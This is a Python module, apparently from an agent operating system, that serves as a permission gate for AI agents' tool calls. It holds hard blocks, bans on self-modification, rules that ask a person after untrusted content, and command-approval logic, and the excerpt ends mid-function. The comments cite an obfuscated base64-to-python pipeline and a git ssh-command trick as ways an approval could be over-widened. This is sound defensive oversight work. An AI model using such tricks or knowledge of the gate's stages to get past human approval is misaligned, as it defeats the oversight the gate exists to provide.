"""The policy decision point (PDP): one gate for every capability in the OS.

Every surface that executes a capability — the main agent's tool loop, subagents,
user apps calling /api/tool, appData, model selection — asks this module first:

    decide(principal, action, resource, context) -> Decision(allow | deny | ask)

Principals are WHO is asking (the user's own agent, an app, a subagent). Grants are
persisted consent (see memory.Store grants table): principal-scoped allow/deny rules
written by install-time manifest approval, the runtime "allow & remember" prompt, or
the Permissions app — and revocable there at any time.

Evaluation order (first hit wins):
    1. hard blocks       — BLOCKED_PATTERNS / deny policies folded into risk="blocked";
                           never overridable by any grant
    2. built-in denies   — apps/subagents may never self-modify the OS or (subagents)
                           re-delegate, regardless of grants
    3. deny grants       — explicit revocations/restrictions; deny wins over allow
    4. allow grants      — persisted consent satisfies the approval requirement:
                           consent already happened when the grant was written
    5. kind defaults     — user: today's autonomy semantics (safe runs, risky asks
                           unless autonomy=full); app: safe runs, everything else asks

The legacy cfg["policies"] fnmatch rules keep working untouched: Toolbox.risk_of()
already folds them into the risk level (deny -> blocked, allow -> safe) before the
PDP runs, so they act as global rules for every principal — grants are the
principal-scoped superset layered on top.
"""

import contextlib
import fnmatch
import json
import os
import re
import time
from dataclasses import dataclass, field
from urllib.parse import urlsplit
from . import integrity
from . import users as usersmod


@dataclass(frozen=True)
class Principal:
    kind: str  # "user" | "app" | "subagent" | "workflow" | "flow" | "system"
    id: str = ""  # "" for the user; app id; subagent/workflow/flow name

    @property
    def label(self) -> str:
        return self.kind if not self.id else f"{self.kind}:{self.id}"


MAIN = Principal("user", "")  # the main agent acts AS the user (today's semantics)

# What Quarantine can hold. The rate ceiling holds the first four by itself; a person holds
# any of them from Oversight (oversight.hold). The user's own agent acts as the user and has
# no row of its own: the pause is what stops it.
HOLDABLE_KINDS = ("app", "subagent", "flow", "pool", "peer", "team", "client")


@dataclass
class Decision:
    effect: str  # "allow" | "deny" | "ask"
    reason: str = ""
    rule: str = ""  # grant id | "hard-block" | "builtin-deny" | "default"
    grant_offer: dict | None = field(default=None)  # ready-to-write grant for "allow & remember"
    action: str = ""    # stamped by decide() so enforcement sites can log verbosely
    resource: str = ""
    audit_id: str = ""  # the ledger row for this decision; stamp its outcome when the call returns
    ethics: dict | None = field(default=None)  # the ethics caution a person confirms by typing (ethics.py)


# The gate's steps in the order `_decide` takes them, in words a person reads. The
# Permissions app draws them as the flow a request goes through, and the Ledger says
# which one decided each row. A request stops at the first step that decides, so
# everything before it was passed and everything after it never looked.
STAGES = (
    ("held", "Security hold", "A security file changed, so agents wait until a person clears it."),
    ("paused", "Paused", "A person paused every agent in Oversight. Nothing runs until they resume."),
    ("hard", "Hard blocks", "Commands that would wreck the machine are always refused."),
    ("ethics", "Ethics", "Harm to others is refused whoever says yes. Deleting lots of yours is typed."),
    ("builtin", "Built-in protection", "Apps, agents and other machines may never change the OS's own rules."),
    ("reach", "Hands", "The tools, folders and sites this agent can reach at all."),
    ("folders", "Company folders", "A company with folders of its own keeps its agents inside them."),
    ("channel", "Channel", "A read-only channel may look but not change anything."),
    ("taint", "Outside content", "After reading a web page or a mail, a change goes to you first."),
    ("rate", "Speed limit", "Too many calls in a short time and it waits in Quarantine."),
    ("team", "Team matrix", "Who may ask whom, between your agents and linked teams."),
    ("rules", "Your rules", "Allow and deny rules, from you, a mission or a remembered approval."),
    ("default", "Default", "Nothing matched, so autonomy decides or a person is asked."),
    ("person", "Always a person", "Power, installs, code from a specialist and setting a device are confirmed every time."),
)
_STAGE_OF_RULE = {
    "integrity-hold": "held", "paused": "paused", "hard-block": "hard", "audit-unavailable": "hard", "ethics": "ethics",
    "builtin-deny": "builtin", "reach": "reach", "company-folders": "folders", "channel-read-only": "channel",
    "taint": "taint", "sealed": "taint", "mission-free": "taint", "quarantined": "rate", "steered": "rate",
    "message-off": "team", "message-flow": "team", "department-same": "team",
    "swarm": "default", "democracy": "default", "io-gate": "rules", "device-ungranted": "default",
    "person": "person", "not-offered": "builtin",
}


def stage_of(rule: str, action: str = "") -> str:
    """Which step of the gate a decision's rule belongs to (see STAGES). A grant id is
    'your rules', except a matrix cell, which is the team's; any other named rule is a
    default (default, roster, team-default, account-undeclared…)."""
    rule = rule or "default"
    if rule in _STAGE_OF_RULE:
        return _STAGE_OF_RULE[rule]
    if re.fullmatch(r"[0-9a-f]{12}", rule):       # a grants row (memory.add_grant)
        return "team" if action == "agent.message" else "rules"
    return "default"


# Non-user principals may never do these, regardless of grants (same spirit as
# BLOCKED_PATTERNS: the framework itself is not up for negotiation).
_SELF_MOD = ["tool:configure_agentos*", "tool:update_soul*", "tool:develop_agentos*",
             "tool:restart_agentos*", "tool:snapshot_os*"]
# Defining a flow writes grants, so anything that could define one could grant itself
# whatever it liked by writing a flow that says so. Only the user's own agent may, and even
# then the flow is created disabled — enabling is what grants, and that stays a human act.
_NO_FLOW_WRITE = [("flow.write", "*"), ("flow.enable", "*")]
# Defining a subagent is the same shape of decision as defining a flow: the
# definition IS a capability set (a model, a tool list, a skill list), so anything
# that could write one could hand itself capabilities by naming them in a new
# agent and then calling it. Only the user's own agent may define one — and
# defining grants nothing by itself, because `agent.invoke` is what asks.
_NO_AGENT_WRITE = [("agent.write", "*")]
# Installing or enabling an OpenClaw plugin is third-party code landing beside the
# agent this machine answers with, and it runs inside OpenClaw's process rather than
# behind this gate — so unlike a tool call, there is no second chance to refuse it
# once it is on. Only the user's own agent may reach the lifecycle at all, and even
# then `plugin.enable` is `risky` and the install lands DISABLED, because enabling
# is what grants. See agentos/ocplugins.py.
_NO_PLUGIN_WRITE = [("plugin.install", "*"), ("plugin.enable", "*")]
# Connecting an MCP server is the same size of decision: it downloads and runs a third
# party's program on this machine, and every tool it brings is offered from then on.
# Only the user's own agent may ask for it, and the person confirms every one
# (tools.ALWAYS_ASK), full autonomy included.
_NO_MCP_INSTALL = [("mcp.install", "*")]
# And a skill from the open: a stranger's procedure the agent will follow from then on.
_NO_SKILL_INSTALL = [("skill.install", "*")]
# The Bento Registry: publishing the person's work for anyone, and installing a stranger's.
# Only the person's own agent may ask, and the person answers each (tools.ALWAYS_ASK).
_NO_REGISTRY = [("registry.publish", "*"), ("registry.install", "*")]
# What this machine is: its folders, its engine, its code, its power, its network, how every
# signed-in browser looks. A definition, an imported bundle or an app naming one of these
# gets nothing, whatever its grants say, and with accounts `_admin_only` is a second lock on
# some of them. MACHINE_TOOLS is the list `tests/test_gate_hardening.py` holds every tool
# against, so a new tool has to be placed. `create_theme` writes script that every browser
# runs. `run_tests` is OUTSIDER_TOOLS: a mission's engineer runs them (jobs.py), and the
# tool's own jail is what bounds that; nothing from outside the team has business there.
MACHINE_TOOLS = ("share_folder", "set_engine", "update_agentos", "power_action", "create_theme",
                 "wifi", "bluetooth", "power_profile", "lock_screen", "manage_models",
                 "create_theme_shell")
_NO_MACHINE = [("folder.share", "*"), ("system.engine", "*"), ("system.update", "*"),
               ("system.power", "*"), ("tool.use", "tool:create_theme*"), ("tool.use", "tool:wifi*"),
               ("tool.use", "tool:bluetooth*"), ("tool.use", "tool:power_profile*"),
               ("tool.use", "tool:lock_screen*"), ("tool.use", "tool:manage_models*")]
OUTSIDER_TOOLS = ("run_tests", "run_evals")
_NO_OUTSIDER = [("tool.use", "tool:run_tests*"), ("tool.use", "tool:run_evals*")]
# And a page drawn over the whole desktop: the person's, and nobody else's to ask for.
_NO_THEME_SHELL = [("theme.shell", "*")]
_DEFINE = (_NO_FLOW_WRITE + _NO_AGENT_WRITE + _NO_PLUGIN_WRITE + _NO_MCP_INSTALL + _NO_SKILL_INSTALL
           + _NO_REGISTRY + _NO_MACHINE + _NO_THEME_SHELL)
# Asking the person for an ability is the team's: the lead, a specialist, a mission's master.
# Never an app's, a peer's, a linked team's or a pool's: none of them is on this team.
_NO_CAPABILITY = [("capability.grant", "*")]
# Moving the desk to another company, or starting one, is the person's own agent's to ask
# and the person's to answer. A specialist, a mission, an app or another machine never.
# The person's goals (goals.py) are the same: theirs, and their own agent's to keep. Whoever
# works on one hears it in the task they are given.
_NO_COMPANY = [("company.switch", "*"), ("company.create", "*"), ("company.people", "*"),
               ("company.write", "*"), ("company.read", "*"), ("schedule.write", "*"),
               ("goal.write", "*"), ("goal.read", "*"),
               ("chat.read", "*")]          # what they said in their other chats (lately.py): their own agent's to look back at
# Convening a huddle is the user's agent's alone. A specialist that could start one
# would be an agent invoking agents (the tree stays two deep); an app or a peer that
# could would be spending on several models with nobody at the keyboard; and a flow's
# consent block has no line for it yet, so it is refused rather than half-granted.
_NO_HUDDLE = [("agent.huddle", "*")]
# Messaging is between SPECIALISTS. An app, a flow's master or a peer is not on the
# team: a flow already has `delegate` for its roster, and anything else messaging an
# agent would be starting work under that agent's name with nobody's consent.
_NO_MESSAGE = [("agent.message", "*")]
# Training a model spends a teacher's calls and then hours of this machine (slm.py). The
# person's agent and their team may ask for it; an app, a peer, a linked team or a machine
# of the community never: none of them is somebody this machine's GPU works for.
_NO_TRAIN = [("model.train", "*")]
# Replaying or keeping a recording (recordings.py) acts in the person's signed-in browser
# with steps nobody is reading as they go: the person's own agent, their specialists and a
# mission may, each step still decided. An app, a peer, a linked team or a pool never.
_NO_RECORDING = [("recording.replay", "*"), ("recording.write", "*")]
# A project's repository, web address and database (projects.py) are the person's work: their
# agent, their specialists and their missions may act on one, each step decided. An app, a peer,
# a linked team or a machine of the community never.
_NO_PROJECT = [("project.preview", "*"), ("project.create", "*"), ("project.write", "*")]
# And starting a project, or changing what one is for and who is on it, is the person's own
# agent's to ask: a specialist or a mission works on a project, it never makes or re-briefs one.
_NO_PROJECT_WRITE = [("project.create", "*"), ("project.write", "*")]
# The scripts the team keeps (scripts.py): the person's agent, their specialists and missions run
# them. An app has run_python under its own consent; nobody from outside runs one.
_NO_SCRIPT = [("script.run", "*"), ("script.write", "*")]
BUILTIN_DENY = {
    "app": [("tool.use", p) for p in _SELF_MOD] + _NO_OUTSIDER + _DEFINE + _NO_HUDDLE + _NO_MESSAGE + _NO_CAPABILITY + _NO_COMPANY + _NO_TRAIN + _NO_RECORDING + _NO_PROJECT + _NO_SCRIPT,
    "subagent": [("tool.use", p) for p in _SELF_MOD] + [("agent.invoke", "*")] + _DEFINE + _NO_HUDDLE + _NO_COMPANY + _NO_PROJECT_WRITE,
    "workflow": [("tool.use", p) for p in _SELF_MOD] + _NO_OUTSIDER + [("agent.invoke", "*")] + _DEFINE + _NO_HUDDLE + _NO_MESSAGE + _NO_CAPABILITY + _NO_COMPANY + _NO_TRAIN + _NO_RECORDING + _NO_PROJECT + _NO_SCRIPT,
    # A flow's master orchestrator is the one principal in the OS that exists to invoke
    # other agents, so the blanket agent.invoke deny above would defeat its purpose. It
    # is still barred from rewriting the OS, and delegation is not free: `_default` gives
    # a flow NO default for agent.invoke, so only a grant written from its own definition
    # (its roster) can satisfy one. The agents it starts run as `subagent`, which IS
    # denied above — which is what makes the tree exactly two deep, enforced by the gate
    # rather than by a counter somebody has to remember to increment.
    "flow": [("tool.use", p) for p in _SELF_MOD] + _DEFINE + _NO_HUDDLE + _NO_MESSAGE + _NO_COMPANY + _NO_PROJECT_WRITE,
    # A peer is another machine holding a minted key to this one's agent-share
    # door. Its entire legitimate reach is `agent.share` — written as a grant
    # when its key is minted, revoked with it — and `_default` denies a peer
    # everything ungranted, so these rows are belt on top of braces: even a
    # hand-written grant must never let a peer near the OS or another agent.
    "peer": [("tool.use", p) for p in _SELF_MOD] + _NO_OUTSIDER + [("agent.invoke", "*")] + _DEFINE + _NO_HUDDLE + _NO_MESSAGE + _NO_CAPABILITY + _NO_COMPANY + _NO_TRAIN + _NO_RECORDING + _NO_PROJECT + _NO_SCRIPT,
    # A linked team's agent (another machine over mTLS, or another account here). Its
    # whole legitimate reach is asking one of YOUR agents a question — agent.message,
    # granted cell by cell — and `_default` refuses everything else before any model
    # default. These rows are belt on top of braces, as for a peer.
    "team": [("tool.use", p) for p in _SELF_MOD] + _NO_OUTSIDER + [("agent.invoke", "*")] + _DEFINE + _NO_HUDDLE + _NO_CAPABILITY + _NO_COMPANY + _NO_TRAIN + _NO_RECORDING + _NO_PROJECT + _NO_SCRIPT,
    # A machine of this machine's community (pool.py): on a leader, a member that thinks
    # with the leader's brain (model.use, granted at admission); on a member, the
    # community handing it work (pool.work, granted at joining). `_default` refuses a
    # pool principal everything else; these rows are the belt on top, as for a peer.
    # An AI app outside Bento holding a key (bentomcp.py). Its own reach is `bento.read` and
    # `bento.change`, part by part; what it asks for runs as the person's agent after their yes.
    "client": [("tool.use", "*"), ("model.use", "*"), ("agent.invoke", "*"), ("agent.share", "*")] + _NO_OUTSIDER + _DEFINE + _NO_HUDDLE + _NO_MESSAGE + _NO_CAPABILITY + _NO_COMPANY + _NO_TRAIN + _NO_RECORDING + _NO_PROJECT + _NO_SCRIPT,
    "pool": [("tool.use", p) for p in _SELF_MOD] + _NO_OUTSIDER + [("agent.invoke", "*")] + _DEFINE + _NO_HUDDLE + _NO_MESSAGE + _NO_CAPABILITY + _NO_COMPANY + _NO_TRAIN + _NO_RECORDING + _NO_PROJECT + _NO_SCRIPT,
}

# tool name -> (action, resource template); anything unlisted is plain tool.use
_FS_READ = {"read_file", "list_dir"}
_MEM = {"remember": ("memory.write", ""), "forget": ("memory.write", ""),
        "remember_way": ("memory.write", ""),
        "recall": ("memory.read", ""), "kg_add": ("kg.write", ""), "kg_query": ("kg.read", "")}
# Media is its own vocabulary rather than another `tool.use` string, because the
# three things it can do have genuinely different consequences: reading an asset
# is free, writing one fills a disk, and generating one spends money at somebody
# else's API. A single action could not express "may look at the gallery, may not
# bill my Higgsfield account".
_MEDIA = {"list_assets": ("media.read", "media:*"),
          "get_asset": ("media.read", ""),
          "save_asset": ("media.write", ""),
          "delete_asset": ("media.write", ""),
          "generate_image": ("media.generate", "media:image"),
          "generate_video": ("media.generate", "media:video")}
# Mail and calendar are read on the PERSON's behalf and are the most personal
# data on the machine, so they are their own actions — "may read my mail" and
# "may fetch a page" must be grantable apart — and a flow declares them as grants
# (flows.declared_grants reads this table). Sending is a third action: a draft in
# a report and a message in somebody's inbox are not the same consequence.
TOOL_ACTIONS = {"mail_search": ("mail.read", "mail:inbox"),
                "mail_read": ("mail.read", "mail:inbox"),
                "mail_send": ("mail.send", ""),
                "calendar_events": ("calendar.read", "calendar:*")}
_SPACE = {"list_spaces": ("space.read", "space:*"),
          "create_space": ("space.write", ""),
          "switch_space": ("space.write", ""),
          "timeline": ("space.read", "")}


TALK_MODES = ("off", "matrix", "swarm")


def team_talk(cfg: dict) -> str:
    """How specialists may message each other: 'off', 'matrix' (the default — each
    pair is a grant, and an empty cell asks) or 'swarm' (every cell a person has not
    explicitly blocked is open). 'democracy' was removed (2026-11) and reads as 'matrix', so a
    machine that had it asks as before. One reading, used by the gate, the tool and every
    surface that shows the switch."""
    v = str(((cfg or {}).get("team") or {}).get("talk") or "matrix").lower()
    return v if v in TALK_MODES else "matrix"


def talk_own(cfg: dict, co: dict | None) -> str:
    """A company's own talk mode, or '' when it uses the Default company's."""
    if not co or not co.get("id"):
        return ""
    from . import fabric as _fabric
    return _fabric.talk_mode_of(cfg, co["id"])


def effective_autonomy(cfg: dict, surface: str = "") -> str:
    """The autonomy a surface really runs at: its channel posture over the machine's setting.
    The gate lowers a decision on this, so an approver answering on the raw setting answered
    yes to the very question "ask over Telegram" had just raised."""
    posture = channel_posture(cfg or {}, surface)
    if posture == "ask":
        return "balanced"
    if posture == "full":
        return "full"
    return str((cfg or {}).get("autonomy") or "balanced")


# Why a person is not asked for a step ALWAYS_ASK names: consent somebody read in full before
# giving it. A flow's definition (its consent screen, at Enable) and an app's manifest (at
# install) are that. So is a rule a person wrote by hand in Permissions. A card's Remember
# is not: it was one click on one step, and it answered a question about something else.
_CONSENT_SOURCES = ("definition", "manifest")


def wrote_on_purpose(grant: dict | None) -> bool:
    if not grant or grant.get("effect", "allow") != "allow":
        return False
    src = str(grant.get("source") or "")
    if src in _CONSENT_SOURCES:
        return True
    return src == "user" and not str(grant.get("note") or "").lower().startswith("allowed")


def _and(xs: list[str]) -> str:
    return xs[0] if len(xs) == 1 else ", ".join(xs[:-1]) + " and " + xs[-1]


# What a remembered command may never do unasked: a script it runs that reads as one of these
# is asked again, whatever the remember said (approvalcard.does, the same reading the card shows).
SEALABLE_TOOLS = ("run_command", "run_python", "run_script")
# How much a chat asks its person (docs/design/blocks.md). The account's own default is the
# autonomy setting read as a mode, and each chat may choose its own. Only a chat has a mode:
# a mission or a flow on its own runs on what was agreed when it was set up.
#   ask   anything that changes something asks          (the old paranoid)
#   auto  reading runs, code runs in the sealed sandbox, the rest asks   (balanced + sealed code)
#   dont  nothing asks but the hard lines and what a person must always confirm   (full)
CHAT_MODES = ("ask", "auto", "dont")
MODE_OF_AUTONOMY = {"paranoid": "ask", "balanced": "auto", "full": "dont"}
AUTONOMY_OF_MODE = {v: k for k, v in MODE_OF_AUTONOMY.items()}
MODE_WORDS = {"ask": "Ask", "auto": "Auto", "dont": "Don't ask"}
MODE_KINDS = ("user", "subagent")        # who works in a chat: your agent and the people it hands to


def account_mode(cfg: dict) -> str:
    """The mode a chat has when it hasn't chosen one: the account's autonomy, as a mode."""
    return MODE_OF_AUTONOMY.get(str((cfg or {}).get("autonomy") or "balanced"), "auto")


def chat_mode(cfg: dict, store, cid: str) -> tuple[str, str]:
    """(mode, where it comes from: 'chat' or 'account') for one conversation."""
    if cid and store is not None:
        try:
            row = store.get_conversation(cid) or {}
        except Exception:                                        # noqa: BLE001
            row = {}
        m = str(row.get("mode") or "")
        if m in CHAT_MODES:
            return m, "chat"
    return account_mode(cfg), "account"      # tools.SEALABLE, kept here to avoid an import cycle
DESTRUCTIVE = ("deletes files", "installs software", "needs administrator rights",
               "touches passwords, keys or tokens", "reaches Bento's own data")


# Auto in the sealed sandbox. The person's answer to a code card after untrusted reading: in this
# chat, code runs without asking when it runs with no network and can change files only in its
# sandbox folder (tools.sealed_argv). A grant row, so Permissions lists it and can remove it.
SEALED_ACTION = "code.sealed"
SEALED_WORDS = ("Code in this chat runs in a sealed sandbox without asking, for up to a day: no "
                "network, and it can change files only in its sandbox folder. It still asks if a "
                "script reads as destructive.")


def sealed_offer(principal, ctx: dict) -> dict | None:
    """The card's Auto button: for code steps in a conversation, by your agent or its people."""
    from .tools import SEALABLE
    cid = str(ctx.get("conversation_id") or "")
    if not cid or ctx.get("tool") not in SEALABLE or \
            getattr(principal, "kind", "") not in ("user", "subagent", "flow"):
        return None
    return {"principal_kind": "*", "principal_id": "*", "action": SEALED_ACTION,
            "resource": f"conv:{cid}", "conversation_id": cid, "sealed": True,
            # the grant is for anyone working in this chat; the card names who is asking now
            "asker_kind": getattr(principal, "kind", ""), "asker_id": getattr(principal, "id", ""),
            "label": "Auto in the sandbox", "note": SEALED_WORDS}


def code_reads_as(name: str, args: dict, base: str = "", stops=None) -> list[str]:
    """What a code step reads as doing that a person must see (DESTRUCTIVE): the command and the
    script it runs, or the Python itself. A reading, not a check."""
    from . import approvalcard
    args = args or {}
    if name == "run_python":
        text = str(args.get("code") or "")
    elif name == "run_script":
        text = str(args.get("_text") or "")
    else:
        cmd = str(args.get("command") or "")
        script = approvalcard.script_of(cmd, str(args.get("cwd") or base or ""))
        text = cmd + "\n" + (script["text"] if script else "")
    return [w for w in approvalcard.does(text, base) if w in (stops or DESTRUCTIVE)]


def remembered_but_destructive(name: str, args: dict, dec, base: str = "") -> list[str]:
    """For a command a remembered grant allowed: what the script it runs (and the line itself)
    now reads as doing that a person must see. A remember on `python3 engine.py*` covers new
    arguments; it never covers that script starting to delete files. A reading, not a check."""
    if name not in ("run_command", "Bash") or dec.effect != "allow" \
            or not re.fullmatch(r"[0-9a-f]{12}", str(dec.rule or "")):
        return []
    from . import approvalcard
    cmd = str((args or {}).get("command") or "")
    script = approvalcard.script_of(cmd, str((args or {}).get("cwd") or base or ""))
    text = cmd + "\n" + (script["text"] if script else "")
    return [w for w in approvalcard.does(text, base) if w in DESTRUCTIVE]


def person_rule(principal, name: str, args: dict, dec, pdp=None, level: str = "",
                base: str = "") -> str:
    """The gate's last word on a tool call: why this step must be a person's ('' when it
    need not). It may turn the decision into an ask. One function, because the agent loop
    and /api/tool used to hold two copies and an app's device set skipped "every set is
    asked" through the second one."""
    from .tools import ALWAYS_ASK, ASK_FROM_SPECIALISTS, RADIO_TOOLS
    must = ""
    args = args or {}
    if dec.rule == "ethics" and dec.effect == "ask":
        # typed at a screen, every time; nothing remembers it (ethics.py)
        dec.grant_offer = None
        return "Bento's ethics check: a person types the words to confirm"
    # A radio's change is asked every time, and reading its status is not a change
    if (name in ALWAYS_ASK or (name in RADIO_TOOLS and level == "risky")) and dec.effect in ("allow", "ask"):
        # confirmed every time, full autonomy included, and never remembered from a card
        row = pdp.grant_row(dec.rule) if pdp is not None and dec.effect == "allow" else None
        if not wrote_on_purpose(row):
            dec.effect = "ask"
            dec.grant_offer = None
            must = "confirmed every time"
    elif name in ASK_FROM_SPECIALISTS and getattr(principal, "kind", "") == "subagent" \
            and dec.effect == "allow" and dec.rule in ("default", ""):
        # code from a specialist: a person says yes each time, and may remember it
        dec.effect = "ask"
        must = "code from a specialist"
    elif name == "device_set" and dec.effect == "allow":
        # a set changes something in the room: a grant says it MAY, a person says yes to
        # each one, whatever the grant or the autonomy (devio.py). From a Zero's own
        # screen the approver sends it to the owner's Telegram (server._linked_approval)
        dec.effect = "ask"
        dec.grant_offer = None
        must = "every set is asked"
    elif name in ("browser_click", "browser_type", "browser_key") and args.get("_commit") \
            and getattr(principal, "kind", "") != "user" and dec.effect == "allow" \
            and dec.rule in ("default", ""):
        # a post, send, submit, payment or delete in the person's signed-in browser, by anyone
        # but their own agent: only a grant says it may (a mission set to post on its own, or a
        # person's remember), so autonomy alone never publishes in their name
        dec.effect = "ask"
        must = f"{args['_commit']} on {args.get('_site') or 'a site'} posts or sends as you"
    elif name == "terminal_send" and args.get("_fg") and dec.effect == "allow" \
            and dec.rule in ("default", ""):
        # keys into a running program in the person's terminal: a person says yes
        dec.effect = "ask"
        dec.grant_offer = None
        must = f"typed into {args['_fg']}, not the shell"
    elif (flags := remembered_but_destructive(name, args, dec, base)):
        # remembered for this script, and the script now reads as destructive: a person says
        # yes again, once (a fresh remember would only cover the same thing again)
        dec.effect = "ask"
        dec.grant_offer = None
        dec.reason = "You remembered this command, but what it runs now " + _and(flags) + \
            ". That's read from its text, so it asks you again."
        must = "a remembered command that now reads as " + _and(flags)
    if dec.effect == "ask" and dec.rule == "taint":
        must = "after untrusted content"
    elif not must and dec.effect == "ask" and dec.rule == "default" \
            and getattr(dec, "action", "") in ("agent.message", "device.get"):
        # Autonomy is what an agent may do. An empty cell of the matrix and a reading nobody
        # permitted are questions autonomy has no answer to: a channel's full-autonomy approver
        # said yes to both. The card's remember stays, because it writes the cell or the grant.
        must = "who may ask whom" if dec.action == "agent.message" else "a reading nobody permitted"
    return must


def _glob_free(text: str) -> str:
    """Model-written text inside a pattern: its * ? [ stand for themselves. `* x` offered
    `**`, and a path of `*/x` offered every file on the disk."""
    return re.sub(r"[*?\[]", lambda m: f"[{m.group(0)}]", text)


def _has_glob(pattern: str) -> bool:
    """A wildcard that is one, not one _glob_free made literal."""
    return bool(re.search(r"[*?]", re.sub(r"\[[*?\[]\]", "", pattern or "")))


# Programs "Always" may cover whole, whatever they are run with. Everything else is remembered
# by its first word of work (`git push`, `npm test`, `make build`), or exactly as typed when
# it opens with a flag. An interpreter or anything that runs another program is never whole:
# `python3 test.py` must not grow into `python3 -c`, nor `git push` into `git -c core.sshCommand=`.
OFFER_WHOLE = {"cd", "ls", "cat", "pwd", "echo", "head", "tail", "wc", "grep", "rg", "tree", "du", "df",
               "stat", "mkdir", "touch", "true", "pytest", "ruff", "mypy", "black", "flake8", "tsc",
               "eslint", "prettier", "jest", "vitest"}
# A program that runs whatever code it is handed on stdin or after -c. Found when the card
# started saying what "Always" covers: `echo <base64> | base64 -d | python3` offered
# {echo*,base64 -d,python3}, which covers ANY script piped into python3. So a line where one
# of these reads its code from the line itself is remembered as exactly itself.
_OFFER_RUNS_CODE = re.compile(r"^(?:python[0-9.]*|pypy[0-9.]*|sh|bash|zsh|dash|ksh|fish|node|nodejs|"
                              r"deno|bun|perl|ruby|php|lua|tclsh|osascript|pwsh|powershell)$")
_CODE_FLAGS = {"-c", "-e", "-", "--eval", "-E", "--command", "-Command", "eval", "-r"}
# A second word that names what runs next, so the third is the thing the person approved
_OFFER_RUNS_NEXT = {"run", "run-script", "exec", "x", "dlx"}


def command_offer(cmd: str) -> str:
    """What "Always" on this command line covers, as the pattern after `tool:run_command `.
    "Approved always, it still asks again" must stay fixed for ordinary commands, and each
    command in a chain is matched on its own (command_covered), so a chain gets one pattern
    per command in it. A line a wildcard can never cover (a redirect, a substitution, a word
    this cannot read) is remembered as exactly itself."""
    from .tools import BACKGROUND, DANGEROUS_META, shell_parse
    cmd = (cmd or "").strip()
    exact = _glob_free(cmd)
    segs = None if DANGEROUS_META.search(cmd) or BACKGROUND.search(cmd) else shell_parse(cmd)
    if not segs:
        return exact
    pats = []
    for words in segs:
        head = words[:3]
        if any(w.any_quote or w.escaped or w.glob or w.brace or re.search(r"[{},]", w.value)
               for w in head[:2]):
            return exact
        vals = [w.value for w in words]
        prog = vals[0].rsplit("/", 1)[-1]
        if _OFFER_RUNS_CODE.match(prog) and (len(vals) == 1 or vals[1] in _CODE_FLAGS
                                              or (len(segs) > 1 and vals[1].startswith("-"))):
            return exact            # its code is in this line or arrives on stdin
        if vals[0] in OFFER_WHOLE:
            pat = f"{vals[0]}*"
        elif len(vals) == 1:
            pat = vals[0]
        elif vals[1].startswith("-"):
            pat = _glob_free(" ".join(vals))
        elif vals[1] in _OFFER_RUNS_NEXT and len(vals) > 2:
            pat = _glob_free(" ".join(vals[:3])) + "*"
        else:
            pat = f"{vals[0]} {vals[1]}*"
        if pat not in pats:
            pats.append(pat)
    if len(pats) == 1:
        return pats[0]
    if any(re.search(r"[{},]", p) for p in pats):
        return exact
    return "{" + ",".join(pats) + "}"


def action_of(name: str, args: dict, mcp=None, ocp=None) -> tuple[str, str]:
    """Map a tool call to (action, resource) — the vocabulary grants are written in.

    Resources: tool:run_command git status · mcp:github/create_issue · skill:webapp-testing
    fs:/home/x/AgentOS/notes.md · net:https://api.github.com/repos · memory:user · kg:*
    agent:subagent/researcher · model:anthropic/claude-sonnet-5 · app:<id>/data
    """
    args = args or {}
    # A tool a hosted OpenClaw plugin registered (agentos/ochost.py). It runs in a
    # Node process AgentOS started, so unlike a plugin left inside OpenClaw's own
    # gateway this call really does pass through here — which is the entire reason
    # for hosting one. It gets its own action rather than another `tool.use`
    # string: "may use the tools this plugin brought" has to be grantable apart
    # from the OS's built-in tools, or installing a plugin would silently widen
    # every grant somebody had already written.
    if name.startswith("ocp_"):
        target = ocp.resolve(name) if ocp else None
        res = f"ocptool:{target[0]}/{target[1]}" if target else f"ocptool:{name[4:]}"
        return "plugin.tool", res
    if name.startswith("mcp_"):
        target = mcp.resolve(name) if mcp else None
        res = f"mcp:{target[0]}/{target[1]}" if target else f"mcp:{name[4:]}"
        return "mcp.use", res
    # Adding, installing or removing an MCP server: its own action, so "may use GitHub's
    # tools" never quietly becomes "may put new programs on this machine"
    # Asking one of the person's apps (appservices): "may call this app" is its own action, so a
    # mission says which apps it may call and nothing else (docs/design/blocks.md, the chain rule)
    if name == "ask_app":
        return "app.call", "app:" + " ".join(str(args.get("app") or "*").split()).lower()[:60]
    # A project (projects.py): a branch and a pull request are the project's own action, so its
    # setting can let them go ahead; deploys, migrations and posts are its extensions' tools,
    # decided like every MCP call
    if name in ("project_push", "project_pr"):
        return "project.preview", "project:" + str(args.get("project") or "*").strip().lower()[:40]
    if name in ("add_mcp_server", "install_mcp_server"):
        who = str(args.get("name") or args.get("registry_name") or "").strip()
        return "mcp.install", f"mcp:{who or '*'}"
    if name in _FS_READ:
        return "fs.read", f"fs:{args.get('path', '') or '*'}"
    # A local file copied to a place it can be fetched from again is a read of that file:
    # fs grants and denies, folder envelopes and hands all decide it, as for read_file.
    if name in ("set_wallpaper", "save_asset"):
        src = str(args.get("source") or "").strip()
        if src and not src.startswith(("http://", "https://")):
            return "fs.read", f"fs:{src}"
    if name == "write_file":
        return "fs.write", f"fs:{args.get('path', '') or '*'}"
    if name == "fetch_url":
        return "net.fetch", f"net:{args.get('url', '') or '*'}"
    # The shared browser. Two actions: looking at pages, and acting on one in the person's
    # signed-in browser. "May read pages" and "may click on my bank's site" are not the
    # same consent, and the resource is the SITE so a grant can name one.
    if name == "replay_recording":
        # the recording that will run, found by the loop from the name (never the model's id)
        return "recording.replay", f"recording:{args.get('_rec') or '*'}"
    if name == "run_script":
        # the file's own bytes, hashed by the loop when it asks (scripts.call), never the caller's word
        return "script.run", str(args.get("_res") or "script:?")
    if name == "save_script":
        return "script.write", f"script:{str(args.get('name') or '*')[:60]}"
    if name == "save_recording":
        return "recording.write", "recording:*"
    if name in ("flow_add_step", "flow_add_browser_steps"):
        return "recording.write", f"recording:{str(args.get('flow') or '*')[:80]}"
    if name in ("browser_click", "browser_type", "browser_key", "browser_upload"):
        # one that can't be taken back (post, send, pay, delete: cdpbrowser.commit_of, read off
        # the page by the loop) is its own action, so a mission can act on a site and still ask
        # a person before it publishes
        if args.get("_commit"):
            return "browser.commit", f"site:{args.get('_site') or '*'}"
        return "browser.act", f"site:{args.get('_site') or '*'}"
    if name == "browser_open":
        from urllib.parse import urlparse
        h = (urlparse(str(args.get("url") or "")).hostname or "").lower()
        return "browser.read", f"site:{(h[4:] if h.startswith('www.') else h) or '*'}"
    if name == "browser_sign_in":
        s = str(args.get("site") or "").strip().lower().split("://")[-1].split("/")[0]
